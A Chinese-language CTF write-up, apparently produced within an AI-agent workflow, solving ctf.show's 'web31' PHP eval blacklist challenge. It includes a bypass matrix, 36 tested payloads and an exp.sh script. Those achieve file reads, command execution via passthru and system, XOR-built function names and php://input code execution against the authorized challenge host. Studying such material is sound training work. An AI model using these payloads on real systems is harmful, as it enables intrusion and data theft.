<!-- kb-excluded: 2026-10-14 操作者裁决 —— 这类题（基础 eval 绕过 / 改配置）属于「我自己就能做出来」，
     留在知识库里只稀释检索信噪比。文件归档在 WPs/_easy/，kb 索引按目录名跳过。-->
# ctf.show web入门·命令执行 web31 — 解题 Writeup

## 题目与已知条件

- **题目名称**：ctf.show web入门 —— 命令执行 **web31**（平台标识 `ctfshow-eval-bypass`，类型：web / PHP 代码执行黑名单绕过）
- **授权目标**：`https://8c63d60f-70e3-4f57-81c6-a01a530a9569.challenge.ctf.show/`
- **题面**：无附件；访问首页即 `highlight_file(__FILE__)` **直接把全部源码印在页面上**（源码泄露，也是本题的"题面"）
- **附件**：无附件
- **站点结构**：单入口 `/`（index.php），`Server: nginx/1.20.1`、`X-Powered-By: PHP/7.3.11`；同目录存在 `flag.php`
- **Flag 格式**：`ctfshow{...}`

首页源码（原样照抄）：

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-04 00:12:34
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-04 00:49:10
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/

error_reporting(0);
if(isset($_GET['c'])){
    $c = $_GET['c'];
    if(!preg_match("/flag|system|php|cat|sort|shell|\.| |\'/i", $c)){
        eval($c);
    }
    
}else{
    highlight_file(__FILE__);
}
```

`flag.php` 内容（`readfile` 读出）：

```php
<?php
// ...同款头部注释...
$flag="ctfshow{56550a26-2bbd-4421-bab3-5e12b0a69e34}";
```

## 关键事实（初始盘点）

| 观察 | 值 |
|---|---|
| 中间件 / 语言 | nginx/1.20.1 + PHP/7.3.11（`X-Powered-By`） |
| 过滤规则 | `preg_match("/flag\|system\|php\|cat\|sort\|shell\|\.\| \|\'/i", $c)` → 禁 `flag` `system` `php` `cat` `sort` `shell` `.` 空格 `'`，且 **只检查 `c` 这一个参数** |
| 工作目录 | `/var/www/html`（`?c=echo\`pwd;ls\`;` → `/var/www/html` + `flag.php` `index.php`） |
| flag 位置 / 形态 | 同目录 `flag.php`，`$flag="...";` —— **纯赋值、不回显**，所以 `include flag.php` 什么都看不到 |
| `disable_functions` | 空（`?c=eval($_GET[0]);&0=var_dump(ini_get("disable_functions"));` → `string(0) ""`） |
| `allow_url_include` | On（`?c=include$_GET[0];&0=php://input` + POST 体成功执行） |
| shell | 反引号可用；`/bin/sh` 是 dash；`$IFS` **在本容器为空**；容器内有 `nl/tac/head/tail/strings/od/xxd/rev/base64/cat`（`command -v` 实测） |
| 运行用户 | `www-data` (uid=82) |

关键原始输出：

```text
$ curl -s 'https://.../?c=var_dump(scandir($_GET[0]));&0=.'
array(4) {
  [0]=> string(1) "."
  [1]=> string(2) ".."
  [2]=> string(8) "flag.php"
  [3]=> string(9) "index.php"
}

$ curl -s 'https://.../?c=readfile($_GET[0]);&0=flag.php'
...
$flag="ctfshow{56550a26-2bbd-4421-bab3-5e12b0a69e34}";
```

## 关键假设（可证伪）

1. **flag 在同目录 `flag.php`** —— **证实**。`var_dump(scandir($_GET[0]));&0=.` 列出 `flag.php`，`readfile` 读到内容。
2. **`system` 等命令函数被禁用** —— **证伪**。`disable_functions` 为空；换成 `?c=$_GET[0]($_GET[1]);&0=system&1=id` 后 `system/passthru/exec/popen/proc_open` 全部可用。首轮"`system` 无输出"的真因是**空格过滤**（`c=system("ls")` 里那个空格被拦），不是函数被禁。
3. **`include "flag.php"` 能直接出 flag** —— **证伪**。只执行赋值、无回显（证据 `evidence/` 与 `include$_GET[0]` 空回显）。必须走 `readfile`/`highlight_file`/伪协议或 shell 打印。
4. **`$IFS`、`{}` 花括号、`head<fla*` 重定向通配这些经典绕法在本容器可用** —— **证伪**，三条全部空回显（详见「失败与调整」）。

## 实际步骤与命令

### 1. 摸形状（拿到源码与过滤规则）

```bash
curl -g -s -i 'https://8c63…ctf.show/'
# → 200，X-Powered-By: PHP/7.3.11；body 为 highlight_file 出来的 index.php 源码
```

### 2. 枚举文件面

```bash
curl -g -s 'https://8c63…ctf.show/?c=var_dump(scandir($_GET[0]));&0=.'
# → flag.php / index.php
```

### 3. 三路独立取源码（互为交叉验证）

```bash
# A. readfile + 第二参数（regex 只查 c）
curl -g -s 'https://.../?c=readfile($_GET[0]);&0=flag.php'
# B. 零外部参数：glob 通配（同时绕 flag / 点 / php 三个词）
curl -g -s 'https://.../?c=readfile(glob("fla*")[0]);'
# C. php://filter 把源码当数据读出来（base64，避免 include 执行）
curl -g -s 'https://.../?c=include$_GET[0];&0=php://filter/convert.base64-encode/resource=flag.php' | base64 -d
```

三路输出逐字一致，flag 出现 3 次。

## 绕过矩阵（6 个独立维度）

> 核心认知：**黑名单禁的是"一种写法"，不是"这件事"**。每个维度都可独立替换，互相组合。

| 维度 | 被禁 | 替代写法 | 本实例实测 |
|---|---|---|---|
| ① 关键字 | `flag` | `fla*` / `fla?????` 通配、`glob("fla*")`、`"$a$b"` 插值拼接、挪到第二参数 | ✅ |
| | `system` | `passthru` / `exec`+`print_r` / `popen`+`stream_get_contents` / `proc_open` / 反引号 / `call_user_func` / `array_map` / 变量函数 | ✅ |
| | `cat` | `tac` / `nl` / `head` / `tail` / `strings` / `od` / `xxd` / `rev` / `base64`；命令名也能用 `/bin/ca?` 通配 | ✅ |
| | `php` | 不用 `phpinfo`；伪协议路径写在第二个参数里 | ✅ |
| | `shell` | 不写 `shell_exec`，用反引号 `` ` `` | ✅ |
| ② 空格 | 字面空格 | `%09`(Tab) / `%0A` / `/**/`(PHP 注释当空白) / `(`括号免空格 `/ <`(重定向) / `$IFS`,`${IFS}`,`$IFS$9`(环境依赖) | ✅ `%09`、`/**/`、括号、`<` |
| ③ 点号 `.` | `.` | `?` / `*` 通配（`?` 正好匹配那个点）；整串挪到第二参数 | ✅ |
| ④ 单引号 | `'` | 双引号 `"…"` 或整串不加引号 | ✅ |
| ⑤ 函数入口（代码注入） | — | `eval` / `assert`(PHP7.3 仍执行字符串) / `create_function("",$code)()` / `$_GET[0]($_GET[1])` / `call_user_func` / `array_map` / `include`+`php://input` | ✅ |
| ⑥ 字符串构造 | — | 异或 `("AAAAAA"^"2825$,")`、取反 `(~"\x8C\x86…")`、变量插值 `"$a$b"`、`$_GET` 参数插值 | ✅ |

**最快解法**（不看任何绕过技巧）：`?c=readfile($_GET[0]);&0=flag.php` —— 把违禁词全放进第二个参数即可，因为 `preg_match` 只作用于 `$c`。

## 已验证 payload 清单（36 条 · 原始输出在 `work/ctfshow-eval-bypass/evidence/`）

| # | payload（`?` 后） | 结果 |
|---|---|---|
| 01 | `c=readfile($_GET[0]);&0=flag.php` | **flag**（源码） |
| 02 | `c=readfile(glob("fla*")[0]);` | **flag**（零外部参数） |
| 03 | `c=highlight_file($_GET[0]);&0=flag.php` | **flag** |
| 04 | `c=show_source($_GET[0]);&0=flag.php` | **flag** |
| 05 | `c=echo(file_get_contents($_GET[0]));&0=flag.php` | **flag**（用括号免空格） |
| 06 | `c=echo%09file_get_contents($_GET[0]);&0=flag.php` | **flag**（Tab 当空格） |
| 07 | `c=echo/**/file_get_contents($_GET[0]);&0=flag.php` | **flag**（注释当空格） |
| 08 | `c=print_r(file($_GET[0]));&0=flag.php` | 数组输出含 **flag** |
| 09 | `c=$f=fopen($_GET[0],"r");while($l=fgets($f))echo$l;&0=flag.php` | **flag** |
| 10 | `c=fpassthru(fopen($_GET[0],"r"));&0=flag.php` | **flag** |
| 11 | `c=include$_GET[0];&0=php://filter/convert.base64-encode/resource=flag.php` | base64 源码，解码含 **flag** |
| 12 | `c=readfile($_GET[0]);&0=php://filter/convert.base64-encode/resource=flag.php` | 同上 |
| 13 | ``c=echo%09`nl%09fla*`;`` | **flag**（官方 wp 标准解，带行号） |
| 14 | ``c=echo`head%09/var/www/html/fla*`;`` | 前 10 行（flag 在第 14 行故未含；证明命令可用） |
| 15 | ``c=echo`strings%09/var/www/html/fla*`;`` | **flag** |
| 16 | ``c=echo`tac%09/var/www/html/fla*`;`` | **flag** |
| 17 | ``c=echo`/bin/ca?%09/var/www/html/fla*`;`` | **flag**（`?` 通配绕 `cat` 关键字） |
| 18 | `c=eval($_GET[0]);&0=system("cat%20/var/www/html/flag.php");` | **flag**（二次传参） |
| 19 | `c=passthru($_GET[0]);&0=id` | `uid=82(www-data)` |
| 20 | `c=$_GET[0]($_GET[1]);&0=system&1=id` | uid（变量函数） |
| 21 | `c=call_user_func($_GET[0],$_GET[1]);&0=system&1=id` | uid |
| 22 | `c=array_map($_GET[0],$_GET[1]);&0=system&1[]=id` | uid |
| 23 | `c=echo(stream_get_contents(popen($_GET[0],"r")));&0=id` | uid |
| 24 | `c=("AAAAAA"^"2825$,")($_GET[0]);&0=id` | uid（**异或**构造 `system`） |
| 25 | `c=(~%8C%86%8C%8B%9A%92)($_GET[0]);&0=id` | uid（**取反**构造 `system`） |
| 26 | `c=$a="sys";$b="tem";("$a$b")($_GET[0]);&0=id` | uid（变量插值拼函数名） |
| 27 | `c=assert($_GET[0]);&0=system("id");` | uid（PHP 7.3 `assert` 仍执行字符串） |
| 28 | `c=$f=create_function("",$_GET[0]);$f();&0=system("cat%20/var/www/html/flag.php");` | **flag** |
| 29 | `c=system("ls");` | 空 —— 字面空格被拦 |
| 30 | `c=echo%20file_get_contents($_GET[0]);&0=flag.php` | 空 —— `%20` 解码成空格被拦 |
| 31 | `c=var_dump(scandir($_GET[0]));&0=.` | 列目录 |
| 32 | `c=include$_GET[0];&0=/etc/hostname` | 任意文件读（证明无 open_basedir 限制） |
| 33a | ``c=echo`tac$IFS/var/www/html/fla*`;`` | 空 —— 本容器 `IFS` 未设置，`$IFS` 塌缩成空串 |
| 33b | ``c=echo`tac$IFS%09/var/www/html/fla*`;`` | **flag** —— 靠后面的 `%09` 兜底（`$IFS` 空也不影响） |
| 34 | ``c=echo`{tac,fl*}`;`` | 空 —— `/bin/sh` 是 dash，不支持 `{}` 花括号展开 |
| 35 | ``c=echo`head<fla*`;`` | 空 —— 本容器「重定向 + 通配」不展开（`head</etc/hostname` 无通配时正常） |
| 36 | `?c=include$_GET[0];&0=php://input` + POST 体 `<?php system("cat /var/www/html/flag.php"); ?>` | **flag**（`allow_url_include=On`） |

## 利用过程（最终有效路线）

1. **读源码定规则**：首页 `highlight_file(__FILE__)` 给出 `eval($_GET['c'])` + 黑名单，且**只过滤 `c`**。
2. **枚举文件面**：`var_dump(scandir($_GET[0]));&0=.` → `flag.php`。
3. **取源码**：`?c=readfile($_GET[0]);&0=flag.php` → `$flag="ctfshow{...}"`。
4. **交叉验证**：`highlight_file` / `php://filter` base64 两路再取一次，三路逐字一致。
5. **（扩展）打通 shell 路线**：`?c=echo%09\`nl%09fla*\`;` —— 反引号执行 + Tab 绕空格 + `nl` 绕 `cat` + `fla*` 绕关键字。

> 本地自检（"先证明能执行、再谈取旗"）：`?c=passthru($_GET[0]);&0=id` → `uid=82(www-data) …`。
> 这一步很重要：它一次性证伪了「函数被禁用」的误判，把失败原因锁定到**空格过滤**。

## 失败与调整

| 尝试 | 结果 | 原因 |
|---|---|---|
| `c=system("ls");` | 空 | `c` 里含**空格**，被正则拦（不是 `system` 被禁） |
| `c=echo file_get_contents($_GET[0]);&0=flag.php` | 空 | 同上，`echo` 与函数之间那个空格被拦 → 改用 `echo(...)` 或 `%09` |
| `c=echo\`nl<fla*\`;` / `head<fla*` | 空 | 本容器**重定向里的通配不展开**（`head</etc/hostname` 正常）；改用参数式 `nl%09fla*` 通过 |
| `c=echo\`tac$IFS/var/www/html/fla*\`;` | 空 | 本容器 `IFS` 未设置，`$IFS` 展开为空串（与老 wp 环境不同）→ 用 `%09` |
| `c=echo\`{tac,fl*}\`;` | 空 | `/bin/sh` 是 **dash**，不支持 `{}` 花括号展开（bash 特性） |
| `c=include$_GET[0];&0=data://text/plain,<?php echo 1;?>` | 空 | 本例 `data://` 未成功（`php://input` 则可用） |
| `c=include$_GET[0];&0=/var/log/nginx/access.log`（日志包含） | 0 字节 | 日志文件可读（`readfile` 同一文件 35KB 正常），但 `include` 会**整文件当 PHP 编译**，日志内容非法 → 全文件拒绝执行。日志包含在本例不成立（那是 web36 的考点） |
| `c=$f=new SplFileObject($_GET[0]);var_dump($f);&0=flag.php` | 空 | `class_exists("SplFileObject")` 为 true，但实例化无输出（原因未定，非必要路径） |
| 首轮 `` `nl /var/www/html/fla*` `` 单独执行空回显 | 复跑正常出内容 | 服务端偶发，**不是过滤**；换法复测后确认 |

## 证据与产物路径

- `work/ctfshow-eval-bypass/evidence/*.txt` — 36 条 payload 的原始响应（`01`~`36`，命名即方法）
  - 其中 **18 条**逐字含 `ctfshow{56550a26-2bbd-4421-bab3-5e12b0a69e34}`
- `work/ctfshow-eval-bypass/exp.sh` — 一键复现（自检 + 三路取旗）
- `board/projects/ctfshow-eval-bypass/` — 黑板：`g001` goal + `f001` verified Fact（`f001 --satisfies--> g001`）
- 说明：本题由主会话单线直做，Steps 未逐步入板；事实以 `f001` + `evidence/` 为准。

## 结果与验证方法

1. **自检（函数可用性）**：`?c=passthru($_GET[0]);&0=id` → `uid=82(www-data) gid=82(www-data) …`（证据 `19-passthru-id.txt`）
2. **取旗（三路独立）**：
   - `?c=readfile($_GET[0]);&0=flag.php`（`01-readfile-2ndparam.txt`）
   - `?c=highlight_file($_GET[0]);&0=flag.php`（`03-highlight_file.txt`）
   - `?c=include$_GET[0];&0=php://filter/convert.base64-encode/resource=flag.php` → `base64 -d`（`11-include-filter-b64.txt`）
3. **取证**：三份原始输出 `grep -o 'ctfshow{[^}]*}'` 结果一致；`fgs verify ctfshow-eval-bypass f001 --from work/…/01-readfile-2ndparam.txt` → `✓ 逐字溯源通过（verified_by=verbatim）`；`fgs confirm --flag ctfshow{…}` 记录 by operator。

## exp

```bash
#!/usr/bin/env bash
# 保存路径：work/ctfshow-eval-bypass/exp.sh
# ctf.show web31：c 参数黑名单只查 c，读同目录 flag.php 即可
set -e
cd "$(dirname "$0")"
T="${1:-https://8c63d60f-70e3-4f57-81c6-a01a530a9569.challenge.ctf.show}"

echo "[*] 自检：函数可用吗"
curl -g -s "$T/?c=passthru(\$_GET[0]);&0=id"; echo

echo "[*] 路线 A：readfile + 第二参数"
curl -g -s "$T/?c=readfile(\$_GET[0]);&0=flag.php" | grep -o 'ctfshow{[^}]*}'

echo "[*] 路线 B：零参数 glob 通配"
curl -g -s "$T/?c=readfile(glob(\"fla*\")[0]);" | grep -o 'ctfshow{[^}]*}'

echo "[*] 路线 C：php://filter base64（防 include 执行）"
curl -g -s "$T/?c=include\$_GET[0];&0=php://filter/convert.base64-encode/resource=flag.php" \
  | base64 -d | grep -o 'ctfshow{[^}]*}'
```

## 最终 Flag

```
ctfshow{56550a26-2bbd-4421-bab3-5e12b0a69e34}
```

**验证方法**：三条互相独立的请求（`readfile` / `highlight_file` / `php://filter`→base64 解码）原始输出逐字一致，证据在 `work/ctfshow-eval-bypass/evidence/{01,03,11}.txt`；黑板 `f001` 已 `fgs verify` 盖章（`verified_by=verbatim`）。

**回执口径**：本题为练习实例，flag 由操作者在对话中确认并授权写 WP（`fgs confirm --flag … --note "operator 要求写 WP"`，`by operator`）；**未走平台判题回执**，故口径为「已解出并由操作者确认」，不宣称"平台已接受"。
